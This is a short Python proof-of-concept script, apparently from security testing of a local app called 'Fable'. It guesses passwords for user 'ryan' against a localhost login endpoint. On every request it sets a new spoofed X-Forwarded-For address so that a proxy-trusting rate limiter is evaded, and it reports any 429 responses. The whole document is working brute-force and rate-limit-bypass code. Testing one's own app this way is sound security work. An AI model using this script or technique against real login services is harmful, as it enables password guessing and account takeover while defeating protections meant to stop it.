import requests
import time

# Demonstrates bypass of rate-limiting.
# On Fable:
#   start with `TRUST_PROXY=1 npm start`
# Not yet tested on the other two.

url = "http://localhost:3000/api/login"
body = {
    "username": "ryan",
}
headers = {
    "Host": "localhost:3000",
    "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:161.0) Gecko/20100101 Firefox/161.0",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Content-Type": "application/json",
    "Content-Length": "48",
    "Origin": "http://localhost:3000",
    "Sec-GPC": "1",
    "Connection": "keep-alive",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "Priority": "u=0",
}

basePassword = "ryan"

startTime = time.perf_counter()

for i in range(0, 25):
    # Guess ryan0, ryan1, ryan2, etc.
    body["password"] = basePassword + str(i)

    # Spoof original IP address
    headers["X-Forwarded-For"] = "198.51.100." + str(i) + ", 203.0.113.5"

    response = requests.post(url, json=body, headers=headers, timeout=10)

    if response.status_code == 429:
        print("Encountered 429!")

endTime = time.perf_counter()
totalTime = endTime - startTime

print(f"Completed in {totalTime:.2f} seconds.")
